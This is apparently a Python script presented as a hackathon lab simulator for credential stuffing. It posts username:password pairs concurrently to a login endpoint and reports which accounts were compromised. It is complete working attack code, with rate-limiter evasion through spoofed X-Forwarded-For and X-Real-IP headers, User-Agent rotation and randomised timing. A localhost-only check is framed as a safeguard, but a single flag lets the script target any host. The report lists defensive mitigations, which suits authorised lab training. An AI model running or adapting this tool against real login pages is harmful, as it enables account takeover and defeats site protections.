import argparse
import asyncio
import csv
import ipaddress
import json
import random
import sys
import time
from dataclasses import dataclass, asdict
from datetime import datetime
from typing import Dict, List, Optional, Tuple
from urllib.parse import urlparse

import aiohttp

try:
    from fake_useragent import UserAgent
except Exception:
    UserAgent = None


LOCAL_ALLOWED_HOSTS = {
    "127.0.0.1",
    "localhost",
    "0.0.0.0"
}


@dataclass
class AttemptResult:
    timestamp: str
    username: str
    password_tested: str
    status: str
    http_status: int
    response_time_ms: int
    user_agent: str
    x_forwarded_for: str
    error: str = ""


class CredentialStuffingEngine:
    """
    Safe local-lab credential stuffing simulator.

    This engine is intended only for:
    - local Flask/DVWA-style lab targets
    - fake users and fake passwords
    - hackathon-authorised environments

    It refuses non-localhost targets by default.
    """

    def __init__(
        self,
        target_url: str,
        credentials_path: str,
        profile: str,
        concurrency: int,
        min_delay: float,
        max_delay: float,
        timeout: int,
        proxy: Optional[str],
        report_prefix: str,
        success_keywords: List[str],
        rate_limit_keywords: List[str],
        allow_lab_host: bool,
    ):
        self.target_url = target_url
        self.credentials_path = credentials_path
        self.profile = profile
        self.concurrency = concurrency
        self.min_delay = min_delay
        self.max_delay = max_delay
        self.timeout = timeout
        self.proxy = proxy
        self.report_prefix = report_prefix
        self.success_keywords = [word.lower() for word in success_keywords]
        self.rate_limit_keywords = [word.lower() for word in rate_limit_keywords]
        self.allow_lab_host = allow_lab_host

        self.credentials: List[Tuple[str, str]] = []
        self.results: List[AttemptResult] = []
        self.successful_logins: List[Dict[str, str]] = []

        self.ua_generator = UserAgent() if UserAgent else None

    def safety_check(self) -> None:
        parsed = urlparse(self.target_url)
        host = parsed.hostname

        if not host:
            print("[!] Invalid target URL.")
            sys.exit(1)

        if host in LOCAL_ALLOWED_HOSTS:
            return

        try:
            ip = ipaddress.ip_address(host)
            if ip.is_loopback:
                return
        except ValueError:
            pass

        if self.allow_lab_host:
            print("[!] Lab host override enabled.")
            print("[!] Make sure this is a Docker/local hackathon target you are authorised to test.")
            return

        print("[!] Safety check failed.")
        print("[!] This tool is restricted to localhost / 127.0.0.1 by default.")
        print("[!] For Docker lab service names, use --allow-lab-host only for authorised local labs.")
        sys.exit(1)

    def load_credentials(self) -> None:
        loaded = []

        with open(self.credentials_path, "r", encoding="utf-8") as file:
            for line in file:
                line = line.strip()

                if not line or line.startswith("#"):
                    continue

                if ":" not in line:
                    continue

                username, password = line.split(":", 1)
                loaded.append((username.strip(), password.strip()))

        self.credentials = loaded

        if not self.credentials:
            print("[!] No credentials loaded.")
            sys.exit(1)

    def random_user_agent(self) -> str:
        fallback_agents = [
            "Mozilla/5.0 Chrome",
            "Mozilla/5.0 Firefox",
            "Mozilla/5.0 Safari",
            "Mozilla/5.0 Edge",
            "PostmanRuntime/7.36.0"
        ]

        if self.ua_generator:
            try:
                return self.ua_generator.random
            except Exception:
                pass

        return random.choice(fallback_agents)

    def random_fake_ip(self) -> str:
        return f"10.0.{random.randint(1, 254)}.{random.randint(10, 250)}"

    def build_headers(self) -> Dict[str, str]:
        """
        Profiles:
        baseline:
            No bypass. Same normal-looking request pattern.

        xff:
            Simulates bypass of weak IP rate limiters that trust X-Forwarded-For.

        ua_delay:
            Simulates bypass of naive bot/rate limiters that rely on same browser identity
            or very fast request bursts.

        full:
            Combines fake client IP header, User-Agent rotation, and timing delay.
        """

        headers = {
            "User-Agent": "Mozilla/5.0 Chrome",
            "Accept": "text/html,application/json,*/*",
            "Content-Type": "application/x-www-form-urlencoded"
        }

        if self.profile in {"ua_delay", "full"}:
            headers["User-Agent"] = self.random_user_agent()

        if self.profile in {"xff", "full"}:
            fake_ip = self.random_fake_ip()
            headers["X-Forwarded-For"] = fake_ip
            headers["X-Real-IP"] = fake_ip

        return headers

    def should_delay(self) -> bool:
        return self.profile in {"ua_delay", "full"}

    def detect_status(self, response_text: str, status_code: int) -> str:
        body = response_text.lower()

        if status_code == 429:
            return "RATE_LIMITED"

        for keyword in self.rate_limit_keywords:
            if keyword in body:
                return "RATE_LIMITED"

        for keyword in self.success_keywords:
            if keyword in body:
                return "SUCCESS"

        return "FAILED"

    async def attempt_login(
        self,
        session: aiohttp.ClientSession,
        username: str,
        password: str,
        semaphore: asyncio.Semaphore,
    ) -> None:
        async with semaphore:
            if self.should_delay():
                await asyncio.sleep(random.uniform(self.min_delay, self.max_delay))

            headers = self.build_headers()
            data = {
                "username": username,
                "password": password
            }

            timestamp = datetime.now().isoformat(timespec="seconds")
            start_time = time.perf_counter()

            try:
                async with session.post(
                    self.target_url,
                    data=data,
                    headers=headers,
                    proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                    allow_redirects=True,
                ) as response:
                    text = await response.text(errors="ignore")
                    elapsed_ms = int((time.perf_counter() - start_time) * 1000)
                    status = self.detect_status(text, response.status)

                    result = AttemptResult(
                        timestamp=timestamp,
                        username=username,
                        password_tested=password,
                        status=status,
                        http_status=response.status,
                        response_time_ms=elapsed_ms,
                        user_agent=headers.get("User-Agent", ""),
                        x_forwarded_for=headers.get("X-Forwarded-For", "not_used"),
                    )

            except Exception as error:
                elapsed_ms = int((time.perf_counter() - start_time) * 1000)

                result = AttemptResult(
                    timestamp=timestamp,
                    username=username,
                    password_tested=password,
                    status="ERROR",
                    http_status=0,
                    response_time_ms=elapsed_ms,
                    user_agent=headers.get("User-Agent", ""),
                    x_forwarded_for=headers.get("X-Forwarded-For", "not_used"),
                    error=str(error),
                )

            self.results.append(result)

            if result.status == "SUCCESS":
                self.successful_logins.append({
                    "username": username,
                    "password": password
                })
                print(f"[+] SUCCESS      {username}:{password}")

            elif result.status == "RATE_LIMITED":
                print(f"[-] RATE_LIMITED {username}:{password}")

            elif result.status == "ERROR":
                print(f"[!] ERROR        {username}:{password} | {result.error}")

            else:
                print(f"[-] FAILED       {username}:{password}")

    async def run(self) -> None:
        self.safety_check()
        self.load_credentials()

        print("\n=== Credential Stuffing Attack Engine ===")
        print(f"Target URL       : {self.target_url}")
        print(f"Credentials      : {len(self.credentials)}")
        print(f"Profile          : {self.profile}")
        print(f"Concurrency      : {self.concurrency}")
        print(f"Burp Proxy       : {self.proxy if self.proxy else 'disabled'}")
        print("Scope            : local/authorised lab only")
        print("MITRE ATT&CK     : T1110.004 - Credential Stuffing")
        print("=========================================\n")

        semaphore = asyncio.Semaphore(self.concurrency)

        connector = aiohttp.TCPConnector(ssl=False)

        async with aiohttp.ClientSession(connector=connector) as session:
            tasks = [
                self.attempt_login(session, username, password, semaphore)
                for username, password in self.credentials
            ]

            await asyncio.gather(*tasks)

        self.write_reports()
        self.print_summary()

    def write_reports(self) -> None:
        json_path = f"{self.report_prefix}.json"
        csv_path = f"{self.report_prefix}.csv"

        total_attempts = len(self.results)
        blocked_attempts = len([r for r in self.results if r.status == "RATE_LIMITED"])
        failed_attempts = len([r for r in self.results if r.status == "FAILED"])
        error_attempts = len([r for r in self.results if r.status == "ERROR"])

        report = {
            "project": "Credential Stuffing Attack Simulator",
            "mitre_attack": "T1110.004 - Credential Stuffing",
            "target": self.target_url,
            "profile": self.profile,
            "total_attempts": total_attempts,
            "successful_logins": len(self.successful_logins),
            "blocked_attempts": blocked_attempts,
            "failed_attempts": failed_attempts,
            "error_attempts": error_attempts,
            "compromised_test_accounts": self.successful_logins,
            "bypass_demonstration": {
                "ip_based_rate_limit_bypass": self.profile in {"xff", "full"},
                "user_agent_rotation": self.profile in {"ua_delay", "full"},
                "random_timing_delay": self.profile in {"ua_delay", "full"},
                "note": "Bypass works only against intentionally weak local lab rate limiters."
            },
            "recommended_mitigations": [
                "Use username-based rate limiting in addition to IP-based rate limiting",
                "Do not blindly trust X-Forwarded-For or X-Real-IP headers",
                "Only trust proxy headers from known reverse proxies",
                "Apply progressive delays after repeated failed attempts",
                "Trigger CAPTCHA after suspicious login behavior",
                "Use device fingerprinting to detect repeated attempts from the same device",
                "Use adaptive authentication for risky login attempts",
                "Enable MFA for all user accounts",
                "Send authentication logs to SIEM for correlation"
            ],
            "attempts": [asdict(result) for result in self.results]
        }

        with open(json_path, "w", encoding="utf-8") as file:
            json.dump(report, file, indent=4)

        with open(csv_path, "w", newline="", encoding="utf-8") as file:
            fieldnames = list(asdict(self.results[0]).keys()) if self.results else []
            writer = csv.DictWriter(file, fieldnames=fieldnames)
            writer.writeheader()
            writer.writerows([asdict(result) for result in self.results])

        print(f"\n[*] JSON report saved: {json_path}")
        print(f"[*] CSV report saved : {csv_path}")

    def print_summary(self) -> None:
        total_attempts = len(self.results)
        successes = len(self.successful_logins)
        blocked = len([r for r in self.results if r.status == "RATE_LIMITED"])
        failed = len([r for r in self.results if r.status == "FAILED"])

        print("\n=== Attack Summary ===")
        print(f"Total attempts     : {total_attempts}")
        print(f"Successful logins  : {successes}")
        print(f"Rate limited       : {blocked}")
        print(f"Failed attempts    : {failed}")

        if self.successful_logins:
            print("\nCompromised test accounts:")
            for item in self.successful_logins:
                print(f"  - {item['username']}:{item['password']}")

        print("\nNext step:")
        print("Run the same attack after enabling strong mitigation on the server.")
        print("======================\n")


def parse_args():
    parser = argparse.ArgumentParser(
        description="Safe local credential stuffing attack engine for hackathon lab"
    )

    parser.add_argument(
        "--target",
        default="http://127.0.0.1:5000/login",
        help="Local login endpoint URL"
    )

    parser.add_argument(
        "--creds",
        default="credentials.txt",
        help="Credential file in username:password format"
    )

    parser.add_argument(
        "--profile",
        choices=["baseline", "xff", "ua_delay", "full"],
        default="baseline",
        help="Attack profile"
    )

    parser.add_argument(
        "--concurrency",
        type=int,
        default=2,
        help="Number of concurrent login attempts. Keep low for lab safety."
    )

    parser.add_argument(
        "--min-delay",
        type=float,
        default=0.5,
        help="Minimum random delay for ua_delay/full profiles"
    )

    parser.add_argument(
        "--max-delay",
        type=float,
        default=2.0,
        help="Maximum random delay for ua_delay/full profiles"
    )

    parser.add_argument(
        "--timeout",
        type=int,
        default=8,
        help="HTTP timeout in seconds"
    )

    parser.add_argument(
        "--proxy",
        default=None,
        help="Optional HTTP proxy, for example Burp: http://127.0.0.1:8080"
    )

    parser.add_argument(
        "--report-prefix",
        default="attack_report",
        help="Output report filename prefix"
    )

    parser.add_argument(
        "--success-keywords",
        nargs="+",
        default=["LOGIN_SUCCESS", "welcome", "dashboard", "logged in"],
        help="Keywords that indicate successful login"
    )

    parser.add_argument(
        "--rate-limit-keywords",
        nargs="+",
        default=["RATE_LIMITED", "too many attempts", "try again later", "blocked"],
        help="Keywords that indicate rate limiting"
    )

    parser.add_argument(
        "--allow-lab-host",
        action="store_true",
        help="Allow non-localhost Docker lab hostnames. Use only in authorised labs."
    )

    return parser.parse_args()


async def main():
    args = parse_args()

    engine = CredentialStuffingEngine(
        target_url=args.target,
        credentials_path=args.creds,
        profile=args.profile,
        concurrency=args.concurrency,
        min_delay=args.min_delay,
        max_delay=args.max_delay,
        timeout=args.timeout,
        proxy=args.proxy,
        report_prefix=args.report_prefix,
        success_keywords=args.success_keywords,
        rate_limit_keywords=args.rate_limit_keywords,
        allow_lab_host=args.allow_lab_host,
    )

    await engine.run()


if __name__ == "__main__":
    asyncio.run(main())